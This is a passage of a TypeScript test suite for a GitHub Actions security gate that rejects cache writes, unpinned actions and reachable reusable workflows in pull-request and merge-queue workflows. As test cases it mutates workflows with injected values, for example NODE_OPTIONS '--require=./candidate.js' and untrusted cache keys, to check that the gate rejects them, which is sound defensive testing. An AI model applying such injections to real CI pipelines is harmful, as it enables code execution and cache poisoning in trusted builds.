                name: 'Install Playwright browsers',
                run: '# never pass --with-deps here: no passwordless sudo\nnode scripts/install-playwright-browsers.mjs chromium\n',
              },
            ],
          },
        },
      };

      expect(
        persistentRunnerPolicyFindings([{ file, document }]).map(
          ({ message }) => message,
        ),
      ).not.toContain(withDepsMessage);
    });

    // Scoped, not blanket: GitHub-hosted images do have passwordless sudo,
    // so the flag is legitimate there and this policy must not claim
    // otherwise.
    test('leaves a github-hosted job alone', () => {
      expect(
        persistentRunnerPolicyFindings([
          {
            file: '.github/workflows/hosted.yml',
            document: {
              jobs: {
                hosted: {
                  'runs-on': 'ubuntu-22.04',
                  steps: [
                    { run: 'npx playwright install chromium --with-deps' },
                  ],
                },
              },
            },
          },
        ]).map(({ message }) => message),
      ).not.toContain(withDepsMessage);
    });
  });
});

describe('the real workflow corpus', () => {
  // Every other test in this file feeds `persistentRunnerPolicyFindings`
  // synthetic documents built from REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA,
  // so they agree with that constant whatever it says. That is how #3443 landed
  // a repin that moved the workflows and the contract test but not this gate:
  // `actionlint-gate` reported 125/125 while the gate itself rejected every
  // workflow on `main`. This test is the independent cross-check — it reads the
  // checked-in workflows through the gate's own loader, so a constant that
  // disagrees with the tree fails here in either direction.
  const workflows = readWorkflowDocuments();

  test('loads the checked-in workflows', () => {
    // Without this, a loader that returned nothing would make the assertion
    // below pass over an empty corpus.
    expect(workflows.length).toBeGreaterThan(10);
    // A parse that yielded documents without `jobs` would give the policy
    // nothing to examine — the same silent pass as an empty corpus.
    expect(
      workflows.filter(
        ({ document }) =>
          typeof document === 'object' &&
          document !== null &&
          Object.hasOwn(document, 'jobs'),
      ).length,
    ).toBeGreaterThan(10);
  });

  test('satisfies the persistent-runner policy it is checked against', () => {
    expect(
      persistentRunnerPolicyFindings(workflows).map(
        ({ file, jobId, message }) => `${file} ${jobId}: ${message}`,
      ),
    ).toEqual([]);
  });

  test('uses one host-manifest lifetime that covers every admitted timeout without heartbeat renewal', () => {
    let directCapacityJobs = 0;
    const capacityFiles: string[] = [];
    let recoveryJobs = 0;
    let reusableCapacityJobs = 0;

    for (const { file, document } of workflows) {
      const jobs =
        (document as { jobs?: Record<string, ParsedWorkflowJob> }).jobs ?? {};
      for (const [jobId, job] of Object.entries(jobs)) {
        const capacityStep = job.steps?.find(
          (step) =>
            typeof step?.uses === 'string' &&
            step.uses.startsWith(
              'kontourai/.github/actions/physical-host-capacity@',
            ),
        );
        if (capacityStep) {
          directCapacityJobs += 1;
          capacityFiles.push(`${file}#${jobId}`);
          expect(String(capacityStep.with?.['owner-lifetime-seconds'])).toBe(
            '7800',
          );
          const timeoutMinutes = job['timeout-minutes'];
          expect(typeof timeoutMinutes).toBe('number');
          if (typeof timeoutMinutes !== 'number') {
            throw new Error('capacity job must declare a numeric timeout');
          }
          expect(timeoutMinutes * 60 + 300).toBeLessThanOrEqual(7800);
        }

        const recoveryStep = job.steps?.find(
          (step) =>
            step?.uses ===
            'kontourai/.github/actions/recover-terminal-capacity-owner@563effe7ec559c6f4fcc6c80b3532acb71d86373',
        );
        if (recoveryStep) {
          recoveryJobs += 1;
          expect(String(recoveryStep.with?.['owner-lifetime-seconds'])).toBe(
            '7800',
          );
        }

        if (job.with?.['capacity-coordination-root'] !== undefined) {
          reusableCapacityJobs += 1;
          expect(String(job.with['capacity-owner-lifetime-seconds'])).toBe(
            '7800',
          );
        }
      }
    }

    // 9 until #1668 moved `nightly-gallery` off the fleet and onto a hosted
    // container, which removed its capacity step and left this pin behind —
    // `main` went red on this line, not on the change that tripped it. A bare
    // count names whoever gates next rather than whoever moved it; the
    // contributing files are listed below so the next removal says which one.
    // 7 until #2416 moved CI Extended's coverage onto parallel hosted shards,
    // which dropped `ci-extended.yml#coverage` from the fleet.
    // Container smoke moved to an isolated GitHub-hosted VM when desktop-win's
    // WSL listener retired.
    expect(directCapacityJobs).toBe(5);
    expect(capacityFiles.sort()).toEqual([
      '.github/workflows/ci-extended.yml#playwright-full',
      '.github/workflows/interactive-workspace-performance.yml#one-hour-collaboration-reference',
      '.github/workflows/interactive-workspace-performance.yml#one-hour-work-board-reference',
      '.github/workflows/interactive-workspace-performance.yml#reference-performance',
      '.github/workflows/windows-vitest-diagnostic.yml#diagnostic',
    ]);
    expect(recoveryJobs).toBe(2);
    expect(reusableCapacityJobs).toBe(0);
  });
});

describe('merge-queue regression workflow policy', () => {
  const file = '.github/workflows/ci.yml';
  function mergeQueueRegressionDocument() {
    const workflow = readWorkflowDocuments().find(
      (candidate) => candidate.file === file,
    );
    expect(workflow).toBeTruthy();
    return structuredClone(workflow?.document) as {
      jobs: Record<
        string,
        { steps: Array<Record<string, unknown>>; [key: string]: unknown }
      >;
      [key: string]: unknown;
    };
  }

  test.each([
    [
      'an aggregate publishing with candidate code',
      (steps: Array<Record<string, unknown>>) => {
        steps[1].with = { ref: 'HEAD' };
      },
    ],
    [
      'an aggregate that runs an action',
      (steps: Array<Record<string, unknown>>) =>
        steps.push({ uses: 'example/reusable@full-sha' }),
    ],
    [
      'an aggregate that runs repository code',
      (steps: Array<Record<string, unknown>>) => {
        steps[0].run = 'node scripts/anything.mjs';
      },
    ],
    [
      'an aggregate with a second shell step',
      (steps: Array<Record<string, unknown>>) =>
        steps.push({ run: 'echo more' }),
    ],
  ])('removes the checkout exemption from %s', (_name, mutate) => {
    const document = mergeQueueRegressionDocument();
    mutate(document.jobs['merge-queue-regression'].steps);
    expect(persistentRunnerPolicyFindings([{ file, document }])).toContainEqual(
      expect.objectContaining({
        file,
        jobId: 'merge-queue-regression',
      }),
    );
  });

  test('rejects reintroducing a full-corpus queue call outside the reviewed bounded topology', () => {
    const document = mergeQueueRegressionDocument();
    document.jobs['merge-integration-full-regression'] = {
      needs: 'fast-checks-plan',
      if: "always() && github.event_name == 'merge_group'",
      uses: './.github/workflows/full-regression.yml',
      permissions: { contents: 'read', actions: 'read' },
      with: {
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        source_sha: '${{ github.sha }}',
        capacity_class: 'integration',
      },
      steps: [],
    };
    expect(persistentRunnerPolicyFindings([{ file, document }])).toContainEqual(
      {
        file,
        jobId: 'merge-integration-full-regression',
        message:
          'pull_request_target router must not add unreviewed jobs or reusable workflows',
      },
    );
  });

  test('rejects a test job that stops checking out the explicit candidate', () => {
    const document = mergeQueueRegressionDocument();
    const checkout = document.jobs.diff.steps.find((step) =>
      String(step.uses).startsWith('actions/checkout@'),
    ) as { with: Record<string, unknown> };
    delete checkout.with.ref;
    expect(persistentRunnerPolicyFindings([{ file, document }])).toContainEqual(
      {
        file,
        jobId: 'diff',
        message:
          'base-controlled PR jobs must explicitly check out the pull-request head repository and SHA',
      },
    );
  });

  test('rejects write permissions and shared caches', () => {
    const widened = mergeQueueRegressionDocument();
    (widened.permissions as Record<string, string>).contents = 'write';
    expect(
      persistentRunnerPolicyFindings([{ file, document: widened }]),
    ).toContainEqual({
      file,
      jobId: 'workflow',
      message:
        'base-controlled PR workflows must declare only permissions: { contents: read }',
    });
    const cached = mergeQueueRegressionDocument();
    cached.jobs.diff.steps.push({
      uses: 'actions/setup-node@820762786026740c76f36085b0efc47a31fe5020',
      with: { cache: 'pnpm' },
    });
    expect(
      persistentRunnerPolicyFindings([{ file, document: cached }]),
    ).toContainEqual({
      file,
      jobId: 'diff',
      message:
        'pull-request and merge-queue workflows must not write a shared cache',
    });
  });
});

describe('trusted Rust caches stay out of pull-request workflows', () => {
  const RUST_CACHE_PREFIX = 'Swatinem/rust-cache@';
  type WorkflowDocument = {
    on: Record<string, unknown>;
    jobs: Record<string, { steps: Array<Record<string, unknown>> }>;
  };
  function workflowDocument(file: string) {
    const workflow = readWorkflowDocuments().find(
      (candidate) => candidate.file === file,
    );
    expect(workflow, file).toBeTruthy();
    return structuredClone(workflow?.document) as WorkflowDocument;
  }

  test('the push-only Android build caches Rust dependencies from main only', () => {
    const file = '.github/workflows/build-android.yml';
    const android = workflowDocument(file);
    expect(Object.keys(android.on).sort()).toEqual([
      'push',
      'workflow_dispatch',
    ]);
    const cache = android.jobs['build-android-verification'].steps.find(
      (step) => String(step.uses).startsWith(RUST_CACHE_PREFIX),
    );
    expect(cache?.uses).toMatch(/^Swatinem\/rust-cache@[0-9a-f]{40}$/);
    expect(
      (cache?.with as Record<string, unknown> | undefined)?.['save-if'],
    ).toBe(
      // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
      "${{ github.ref == 'refs/heads/main' }}",
    );
    expect(
      persistentRunnerPolicyFindings([{ file, document: android }]),
    ).toEqual([]);
  });

  test.each([
    '.github/workflows/desktop-rust.yml',
    '.github/workflows/windows-pr-verification.yml',
    '.github/workflows/build-ios.yml',
  ])('rejects the same Rust cache in the pull-request workflow %s', (file) => {
    const document = workflowDocument(file);
    const android = workflowDocument('.github/workflows/build-android.yml');
    const cache = android.jobs['build-android-verification'].steps.find(
      (step) => String(step.uses).startsWith(RUST_CACHE_PREFIX),
    );
    const [jobId, job] = Object.entries(document.jobs).find(([, candidate]) =>
      JSON.stringify(candidate).includes('actions/checkout@'),
    ) as [string, { steps: Array<Record<string, unknown>> }];
    const before = persistentRunnerPolicyFindings([{ file, document }]);
    job.steps.push(structuredClone(cache) as Record<string, unknown>);
    const after = persistentRunnerPolicyFindings([{ file, document }]);
    expect(before.filter((finding) => finding.jobId === jobId)).toEqual([]);
    expect(after).toContainEqual({
      file,
      jobId,
      message:
        'base-controlled PR workflows must not add unreviewed custom actions or reusable execution',
    });
  });
});

describe('pull-request and merge-queue workflows restore shared caches only', () => {
  const IOS = '.github/workflows/build-ios.yml';
  const IOS_JOB = 'build-ios-verification';
  const WARMER = '.github/workflows/ios-rust-cache-warm.yml';
  const WRITE =
    'pull-request and merge-queue workflows must not write a shared cache';
  const CACHE_MODE =
    'pull-request and merge-queue workflows must not declare cache-mode';
  const RESTORE =
    'shared-cache restore in a pull-request or merge-queue workflow must be the reviewed pinned actions/cache/restore in a listed job';
  const SAVE_ACTION =
    'actions/cache/save@55cc8345863c7cc4c66a329aec7e433d2d1c52a9';
  type Doc = {
    [key: string]: unknown;
    on: Record<string, unknown>;
    jobs: Record<
      string,
      { steps: Array<Record<string, unknown>>; [key: string]: unknown }
    >;
  };
  function doc(file: string) {
    const workflow = readWorkflowDocuments().find(
      (candidate) => candidate.file === file,
    );
    if (!workflow) throw new Error(`Expected ${file}.`);
    return structuredClone(workflow.document) as Doc;
  }
  function cacheFindings(file: string, document: Doc) {
    return persistentRunnerPolicyFindings([{ file, document }]).filter(
      ({ message }) => [WRITE, CACHE_MODE, RESTORE].includes(message),
    );
  }
  function iosRestoreStep(document: Doc) {
    const step = document.jobs[IOS_JOB].steps.find(
      (candidate) => candidate.uses === REVIEWED_CACHE_RESTORE_ACTION,
    );
    if (!step) throw new Error('Expected the reviewed iOS cache restore.');
    return step;
  }

  test('the reviewed iOS restore and the trusted warmer pass unchanged (false-positive control)', () => {
    // The restore is really there: without this, a deleted restore would make
    // the empty-findings assertion below vacuous.
    expect(iosRestoreStep(doc(IOS)).with).toBeTruthy();
    expect(
      persistentRunnerPolicyFindings([{ file: IOS, document: doc(IOS) }]),
    ).toEqual([]);
    const warmer = doc(WARMER);
    expect(Object.keys(warmer.on).sort()).toEqual([
      'push',
      'schedule',
      'workflow_dispatch',
    ]);
    expect(
      warmer.jobs.warm.steps.some((step) => step.uses === SAVE_ACTION),
    ).toBe(true);
    expect(
      persistentRunnerPolicyFindings([{ file: WARMER, document: warmer }]),
    ).toEqual([]);
  });

  test.each(['fast-checks-plan', 'fast-checks-shard', 'fast-checks-statics'])(
    'refuses changed Chromium cache authority in %s',
    (jobId) => {
      const file = '.github/workflows/ci.yml';
      for (const mutate of [
        (step: Record<string, any>) => {
          step.with.path = '.';
        },
        (step: Record<string, any>) => {
          step.with.key = 'untrusted';
        },
        (step: Record<string, any>) => {
          step.with['restore-keys'] = 'untrusted-';
        },
        (step: Record<string, any>) => {
          step.env = { NODE_OPTIONS: '--require=./candidate.js' };
        },
        (step: Record<string, any>) => {
          step.if = 'always()';
        },
        (step: Record<string, any>) => {
          step.uses = SAVE_ACTION;
        },
      ]) {
        const document = doc(file);
        const step = document.jobs[jobId].steps.find(
          (candidate) => candidate.name === 'Restore trusted Chromium cache',
        );
        if (!step) throw new Error('Expected Chromium restore');
        mutate(step);
        const findings = persistentRunnerPolicyFindings([{ file, document }]);
        expect(
          findings.some(
            (finding) =>
              finding.jobId === jobId &&
              [
                WRITE,
                RESTORE,
                'pull_request_target router jobs must not add unreviewed custom actions',
              ].includes(finding.message),
          ),
        ).toBe(true);
      }
    },
  );

  test.each([
    ['a save subaction', { uses: SAVE_ACTION, with: { path: 'x', key: 'k' } }],
    [
      'the combined restore+save action',
      {
        uses: 'actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9',
        with: { path: 'x', key: 'k' },
      },
    ],
    [
      'setup-node cache',
      {
        uses: 'actions/setup-node@820762786026740c76f36085b0efc47a31fe5020',
        with: { 'node-version-file': '.nvmrc', cache: 'pnpm' },
      },
    ],
    [
      'rust-cache',
      {
        uses: 'Swatinem/rust-cache@6323deb102c322ba6fcbdcafc7e3dddab59af2b6',
      },
    ],
  ])('rejects %s in the listed iOS job', (_name, step) => {
    const document = doc(IOS);
    document.jobs[IOS_JOB].steps.push(structuredClone(step));
    expect(cacheFindings(IOS, document)).toEqual([
      { file: IOS, jobId: IOS_JOB, message: WRITE },
    ]);
  });

  test('rejects a cache save in a merge-queue-only workflow outside the base-controlled set', () => {
    const document: Doc = {
      on: { merge_group: { types: ['checks_requested'] } },
      permissions: { contents: 'read' },
      jobs: {
        build: {
          'runs-on': 'ubuntu-22.04',
          steps: [{ uses: SAVE_ACTION, with: { path: 'x', key: 'k' } }],
        },
      },
    };
    expect(cacheFindings('.github/workflows/queue-only.yml', document)).toEqual(
      [
        {
          file: '.github/workflows/queue-only.yml',
          jobId: 'build',
          message: WRITE,
        },
      ],
    );
  });

  test.each([
    [
      'workflow',
      (document: Doc) => {
        document['cache-mode'] = 'write';
      },
    ],
    [
      'job',
      (document: Doc) => {
        document.jobs[IOS_JOB]['cache-mode'] = 'read';
      },
    ],
  ])(
    'rejects a %s-level cache-mode key, whatever its value',
    (level, mutate) => {
      const document = doc(IOS);
      mutate(document);
      expect(cacheFindings(IOS, document)).toEqual([
        {
          file: IOS,
          jobId: level === 'workflow' ? 'workflow' : IOS_JOB,
          message: CACHE_MODE,
        },
      ]);
    },
  );

  test('rejects the reviewed restore in an unlisted pull-request workflow', () => {
    const file = '.github/workflows/windows-pr-verification.yml';
    const document = doc(file);
    const restore = iosRestoreStep(doc(IOS));
    const [jobId, job] = Object.entries(document.jobs).find(([, candidate]) =>
      JSON.stringify(candidate).includes('actions/checkout@'),
    ) as [string, Doc['jobs'][string]];
    expect(cacheFindings(file, document)).toEqual([]);
    job.steps.push(structuredClone(restore));
    expect(cacheFindings(file, document)).toEqual([
      { file, jobId, message: RESTORE },
    ]);
  });

  test('rejects the reviewed restore in an unlisted job of the listed workflow', () => {
    const document = doc(IOS);
    document.jobs.classify.steps.push(
      structuredClone(iosRestoreStep(document)),
    );
    expect(cacheFindings(IOS, document)).toEqual([
      { file: IOS, jobId: 'classify', message: RESTORE },
    ]);
  });

  test.each([
    'actions/cache/restore@v6',
    'actions/cache/restore@0c45773b623bea8c8e75f6e6b6b1926af01a47e3',
  ])('rejects a restore not pinned to the reviewed SHA (%s)', (uses) => {
    const document = doc(IOS);
    iosRestoreStep(document).uses = uses;
    expect(cacheFindings(IOS, document)).toEqual([
      { file: IOS, jobId: IOS_JOB, message: RESTORE },
    ]);
  });
});

describe('untrusted-workflow cache policy follows callees and allowlists actions (#2365)', () => {
  const CI = '.github/workflows/ci.yml';
  const FULL = '.github/workflows/full-regression.yml';
  const IOS = '.github/workflows/build-ios.yml';
  const SECURITY = '.github/workflows/security-analysis.yml';
  const WRITE =
    'pull-request and merge-queue workflows must not write a shared cache';
  const CACHE_MODE =
    'pull-request and merge-queue workflows must not declare cache-mode';
  const CALLEE_CACHE_MODE = 'reusable workflows must not declare cache-mode';
  const RESTORE =
    'shared-cache restore in a pull-request or merge-queue workflow must be the reviewed pinned actions/cache/restore in a listed job';
  const AUTO_CACHE =
    'setup-node in a pull-request or merge-queue workflow must set package-manager-cache: false';
  const TRAP =
    'CodeQL init in a pull-request or merge-queue workflow must turn trap-caching off, at least under pull_request_target';
  const UNREVIEWED =
    'pull-request and merge-queue workflows may only use actions and reusable workflows whose cache behavior is reviewed in UNTRUSTED_ACTION_CACHE_POLICY';
  const MISSING_CALLEE =
    'reusable workflow called from a pull-request or merge-queue job was not found';
  const CACHE_MESSAGES = [
    WRITE,
    CACHE_MODE,
    CALLEE_CACHE_MODE,
    RESTORE,
    AUTO_CACHE,
    TRAP,
    UNREVIEWED,
    MISSING_CALLEE,
  ];
  const UNTRUSTED = ['pull_request', 'pull_request_target', 'merge_group'];
  const expr = (inner: string) => `\${{ ${inner} }}`;
  const SHA = '0123456789abcdef0123456789abcdef01234567';
  const SAVE = {
    uses: `actions/cache/save@${SHA}`,
    with: { path: 'x', key: 'k' },
  };
  type Step = Record<string, unknown> & {
    uses?: string;
    with?: Record<string, unknown>;
    env?: Record<string, unknown>;
  };
  type Job = Record<string, unknown> & { steps?: Step[]; uses?: string };
  type Doc = Record<string, unknown> & {
    on: unknown;
    jobs: Record<string, Job>;
  };
  type Workflow = { file: string; document: Doc };

  let parsed: Workflow[] | undefined;
  const real = () => {
    parsed ??= readWorkflowDocuments() as unknown as Workflow[];
    // Not structuredClone: a step aliased into several jobs parses as one
    // shared object, and a mutation here must reach only the job it names.
    return JSON.parse(JSON.stringify(parsed)) as Workflow[];
  };
  const docOf = (workflows: Workflow[], file: string) => {
    const found = workflows.find((workflow) => workflow.file === file);
    if (!found) throw new Error(`Expected ${file}.`);
    return found.document;
  };
  const cacheFindings = (workflows: Workflow[]) =>
    persistentRunnerPolicyFindings(workflows).filter(
      ({ message }: { message: string }) => CACHE_MESSAGES.includes(message),
    );
  const triggersOf = (document: Doc) =>
    typeof document.on === 'string'
      ? [document.on]
      : Array.isArray(document.on)
        ? document.on
        : Object.keys((document.on as object) ?? {});
  const isUntrusted = (document: Doc) =>
    triggersOf(document).some((trigger) => UNTRUSTED.includes(trigger));
  const oneStepWorkflow = (
    on: unknown,
    step: Step,
    file = 'synthetic.yml',
  ) => ({
    file: `.github/workflows/${file}`,
    document: {
      on,
      jobs: { build: { 'runs-on': 'ubuntu-22.04', steps: [step] } },
    } as Doc,
  });

  test('the real workflows produce no cache findings (false-positive control)', () => {
    const workflows = real();
    expect(cacheFindings(workflows)).toEqual([]);
    // Non-vacuity: the corpus still exercises every rule below.
    const untrustedSteps = workflows
      .filter(({ document }) => isUntrusted(document))
      .flatMap(({ document }) =>
        Object.values(document.jobs).flatMap((job) => job.steps ?? []),
      );
    const uses = (prefix: string) =>
      untrustedSteps.filter((step) => String(step.uses).startsWith(prefix));
    expect(uses('actions/setup-node@').length).toBeGreaterThan(0);
    expect(
      uses('kontourai/station/.github/actions/setup-verified-pnpm@').length,
    ).toBeGreaterThan(0);
    expect(uses('github/codeql-action/init@')).toHaveLength(1);
    expect(uses('actions/cache/restore@')).toHaveLength(4);
    // The one live untrusted -> reusable-workflow edge, and the cache it would
    // reach if its guard ever stopped excluding untrusted events.
    expect(docOf(workflows, CI).jobs['full-regression'].uses).toBe(`./${FULL}`);
    expect(
      docOf(workflows, FULL).jobs.static.steps?.find((step) =>
        String(step.uses).startsWith('actions/setup-node@'),
      )?.with?.['package-manager-cache'],
    ).toBe(false);
  });

  describe('reusable-workflow callees', () => {
    const calledFrom = (callerFile: string, callerJob: string, job: string) =>
      `${job} (called from ${callerFile} job '${callerJob}')`;

    test('ci.yml -> full-regression.yml is unreachable from untrusted events, and the gate proves it from the if:', () => {
      const workflows = real();
      const caller = docOf(workflows, CI).jobs['full-regression'];
      expect(caller.if).toBe(
        expr(
          "always() && !cancelled() && github.event_name != 'pull_request_target' && github.event_name == 'workflow_dispatch'",
        ),
      );
      expect(cacheFindings(workflows)).toEqual([]);
      // No automatic queue call reaches the full corpus anymore. Adding
      // a cache there is safe for the dispatch-only call, not for untrusted CI.
      const node = docOf(workflows, FULL).jobs.static.steps?.find((step) =>
        String(step.uses).startsWith('actions/setup-node@'),
      );
      if (!node?.with) throw new Error('Setup Node missing');
      node.with.cache = 'pnpm';
      delete node.with['package-manager-cache'];
      expect(cacheFindings(workflows)).toEqual([]);
      // Drop the conjunct that excludes merge_group and ci.yml's call
      // becomes reachable too.
      caller.if = expr(
        "always() && !cancelled() && github.event_name != 'pull_request_target'",
      );
      const jobId = calledFrom(CI, 'full-regression', 'static');
      expect(cacheFindings(workflows)).toEqual(
        expect.arrayContaining([
          { file: FULL, jobId, message: WRITE },
          { file: FULL, jobId, message: AUTO_CACHE },
        ]),
      );
      expect(cacheFindings(workflows)).toHaveLength(2);
    });

    test.each([
      ['no if', undefined, ['pull_request_target'], true],
      ['boolean false', false, ['pull_request_target'], false],
      [
        'wrapped equality',
        expr("github.event_name == 'workflow_dispatch'"),
        ['pull_request_target', 'merge_group'],
        false,
      ],
      [
        'bare equality',
        "github.event_name == 'workflow_dispatch'",
        ['pull_request_target'],
        false,
      ],
      [
        'case-insensitive comparison',
        expr("github.event_name == 'Workflow_Dispatch'"),
        ['pull_request_target'],
        false,
      ],
      [
        // GitHub compares strings case-insensitively, so this IS reachable;
        // a case-sensitive reading would wrongly prove it unreachable.
        'case-variant equality that still matches',
        expr("github.event_name == 'Merge_Group'"),
        ['merge_group'],
        true,
      ],
      [
        'inequality that excludes the only untrusted trigger',
        expr("always() && github.event_name != 'pull_request_target'"),
        ['pull_request_target'],
        false,
      ],
      [
        'inequality that leaves merge_group',
        expr("always() && github.event_name != 'pull_request_target'"),
        ['pull_request_target', 'merge_group'],
        true,
      ],
      [
        'parenthesized conjunction',
        expr("(always() && github.event_name == 'workflow_dispatch')"),
        ['merge_group'],
        false,
      ],
      [
        'top-level disjunction',
        expr(
          "github.event_name == 'workflow_dispatch' || github.event_name == 'merge_group'",
        ),
        ['merge_group'],
        true,
      ],
      [
        'disjunction after a conjunction',
        expr("github.event_name == 'workflow_dispatch' && always() || true"),
        ['merge_group'],
        true,
      ],
      [
        'negation it cannot read',
        expr("!(github.event_name == 'merge_group')"),
        ['merge_group'],
        true,
      ],
      [
        'function it cannot read',
        expr("contains(github.event_name, 'dispatch')"),
        ['merge_group'],
        true,
      ],
      [
        'template string',
        `x ${expr("github.event_name == 'workflow_dispatch'")}`,
        ['merge_group'],
        true,
      ],
      [
        // Two expressions with text between them are one truthy template
        // string to GitHub, not a conjunction.
        'two expressions joined by literal text',
        `${expr('always()')} && github.event_name == 'workflow_dispatch' && ${expr('true')}`,
        ['merge_group'],
        true,
      ],
      [
        'operators inside a string literal',
        expr(
          "github.event_name == 'a || b' && github.event_name == 'workflow_dispatch'",
        ),
        ['merge_group'],
        false,
      ],
    ])('callee reachability: %s', (_name, condition, triggers, reachable) => {
      const caller = {
        file: '.github/workflows/caller.yml',
        document: {
          on: Object.fromEntries(triggers.map((trigger) => [trigger, {}])),
          jobs: {
            call: {
              ...(condition === undefined ? {} : { if: condition }),
              uses: './.github/workflows/callee.yml',
            },
          },
        } as Doc,
      };
      const callee = oneStepWorkflow({ workflow_call: {} }, SAVE, 'callee.yml');
      expect(cacheFindings([caller, callee])).toEqual(
        reachable
          ? [
              {
                file: callee.file,
                jobId: calledFrom(caller.file, 'call', 'build'),
                message: WRITE,
              },
            ]
          : [],
      );
    });

    test('a nested call is judged against the events its caller narrowed to', () => {
      // outer narrows merge_group+pull_request_target to merge_group; inner
      // excludes merge_group, so nothing reaches the leaf. Passing the
      // caller's full set instead would leave pull_request_target reachable.
      const caller = {
        file: '.github/workflows/caller.yml',
        document: {
          on: { merge_group: {}, pull_request_target: {} },
          jobs: {
            outer: {
              if: expr("github.event_name == 'merge_group'"),
              uses: './.github/workflows/middle.yml',
            },
          },
        } as Doc,
      };
      const middle = {
        file: '.github/workflows/middle.yml',
        document: {
          on: { workflow_call: {} },
          jobs: {
            inner: {
              if: expr("github.event_name != 'merge_group'"),
              uses: './.github/workflows/leaf.yml',
            },
          },
        } as Doc,
      };
      const leaf = oneStepWorkflow({ workflow_call: {} }, SAVE, 'leaf.yml');
      expect(cacheFindings([caller, middle, leaf])).toEqual([]);
      middle.document.jobs.inner.if = undefined;
      expect(cacheFindings([caller, middle, leaf])).toHaveLength(1);
    });

    test('follows a callee of a callee, carrying the caller chain', () => {
      const caller = {
        file: '.github/workflows/caller.yml',
        document: {
          on: { merge_group: {} },
          jobs: { outer: { uses: './.github/workflows/middle.yml' } },
        } as Doc,
      };
      const middle = {
        file: '.github/workflows/middle.yml',
        document: {
          on: { workflow_call: {} },
          jobs: { inner: { uses: './.github/workflows/leaf.yml' } },
        } as Doc,
      };
      const leaf = oneStepWorkflow({ workflow_call: {} }, SAVE, 'leaf.yml');
      const middleJob = calledFrom(caller.file, 'outer', 'inner');
      expect(cacheFindings([caller, middle, leaf])).toEqual([
        {
          file: leaf.file,
          jobId: calledFrom(middle.file, middleJob, 'build'),
          message: WRITE,
        },
      ]);
    });

    test('refuses even the reviewed restore inside a callee', () => {
      const workflows = real();
      const restore = docOf(workflows, IOS).jobs[
        'build-ios-verification'
      ].steps?.find((step) => step.uses === REVIEWED_CACHE_RESTORE_ACTION);
      expect(restore).toBeTruthy();
      docOf(workflows, CI).jobs['full-regression'].if = undefined;
      docOf(workflows, FULL).jobs.static.steps = [
        structuredClone(restore) as Step,
      ];
      expect(cacheFindings(workflows)).toContainEqual({
        file: FULL,
        jobId: calledFrom(CI, 'full-regression', 'static'),
        message: RESTORE,
      });
    });

    test('fails closed when a reachable callee is missing', () => {
      const workflows = real().filter(({ file }) => file !== FULL);
      expect(cacheFindings(workflows)).toEqual([]);
      docOf(workflows, CI).jobs['full-regression'].if = undefined;
      expect(cacheFindings(workflows)).toEqual([
        { file: CI, jobId: 'full-regression', message: MISSING_CALLEE },
      ]);
    });

    test.each(['workflow', 'job'])(
      'rejects a %s-level cache-mode in any workflow_call callee, called or not',
      (level) => {
        const workflows = real();
        const full = docOf(workflows, FULL);
        expect(cacheFindings(workflows)).toEqual([]);
        if (level === 'workflow') full['cache-mode'] = 'write';
        else full.jobs.static['cache-mode'] = 'write';
        expect(cacheFindings(workflows)).toEqual([
          {
            file: FULL,
            jobId: level === 'workflow' ? 'workflow' : 'static',
            message: CALLEE_CACHE_MODE,
          },
        ]);
      },
    );

    test('allows only the reviewed remote reusable workflow', () => {
      const reviewed = {
        file: '.github/workflows/scan.yml',
        document: {
          on: { pull_request: {} },
          jobs: { scan: { uses: SECRET_SCAN_REUSABLE_WORKFLOW } },
        } as Doc,
      };
      expect(cacheFindings([reviewed])).toEqual([]);
      reviewed.document.jobs.scan.uses = `kontourai/.github/.github/workflows/other.yml@${SHA}`;
      expect(cacheFindings([reviewed])).toEqual([
        { file: reviewed.file, jobId: 'scan', message: UNREVIEWED },
      ]);
    });
  });

  test('every real untrusted setup-node step must turn off package-manager-cache', () => {
    const workflows = real();
    let checked = 0;
    for (const { file, document } of workflows) {
      if (!isUntrusted(document)) continue;
      for (const [jobId, job] of Object.entries(document.jobs)) {
        for (const step of job.steps ?? []) {
          if (!String(step.uses).startsWith('actions/setup-node@')) continue;
          checked += 1;
          expect(step.with?.['package-manager-cache'], `${file} ${jobId}`).toBe(
            false,
          );
          for (const value of [undefined, true, 'true']) {
            const mutated = real();
            const target = docOf(mutated, file).jobs[jobId].steps?.find(
              (candidate) =>
                String(candidate.uses).startsWith('actions/setup-node@'),
            ) as Step;
            if (value === undefined)
              delete target.with?.['package-manager-cache'];
            else
              (target.with as Record<string, unknown>)[
                'package-manager-cache'
              ] = value;
            expect(cacheFindings(mutated), `${file} ${jobId} ${value}`).toEqual(
              [{ file, jobId, message: AUTO_CACHE }],
            );
          }
        }
      }
    }
    expect(checked).toBeGreaterThan(0);
    const quoted = oneStepWorkflow(
      { merge_group: {} },
      { uses: SETUP_NODE_ACTION, with: { 'package-manager-cache': 'false' } },
    );
    expect(cacheFindings([quoted])).toEqual([]);
  });

  describe('cache-capable actions are allowlisted, case-insensitively', () => {
    const noAutoCache = { 'package-manager-cache': false };
    test.each([
      [
        'Actions/Cache (restore+save)',
        { uses: `Actions/Cache@${SHA}` },
        [WRITE],
      ],
      ['ACTIONS/CACHE/SAVE', { uses: `ACTIONS/CACHE/SAVE@${SHA}` }, [WRITE]],
      ['swatinem/Rust-Cache', { uses: `swatinem/Rust-Cache@${SHA}` }, [WRITE]],
      [
        'a case-variant of the reviewed restore',
        { uses: REVIEWED_CACHE_RESTORE_ACTION.replace('actions/', 'Actions/') },
        [RESTORE],
      ],
      [
        'Actions/Setup-Node cache',
        {
          uses: SETUP_NODE_ACTION.replace(
            'actions/setup-node',
            'Actions/Setup-Node',
          ),
          with: { cache: 'npm', ...noAutoCache },
        },
        [WRITE],
      ],
      [
        'setup-go with its default cache',
        { uses: `actions/setup-go@${SHA}` },
        [WRITE],
      ],
      [
        'setup-go with cache: false',
        { uses: `actions/setup-go@${SHA}`, with: { cache: false } },
        [],
      ],
      [
        'setup-python cache',
        { uses: `actions/setup-python@${SHA}`, with: { cache: 'pip' } },
        [WRITE],
      ],
      [
        'setup-python without cache',
        { uses: `actions/setup-python@${SHA}` },
        [],
      ],
      [
        'setup-java cache',
        { uses: `Actions/Setup-Java@${SHA}`, with: { cache: 'gradle' } },
        [WRITE],
      ],
      [
        'setup-dotnet cache',
        { uses: `actions/setup-dotnet@${SHA}`, with: { cache: true } },
        [WRITE],
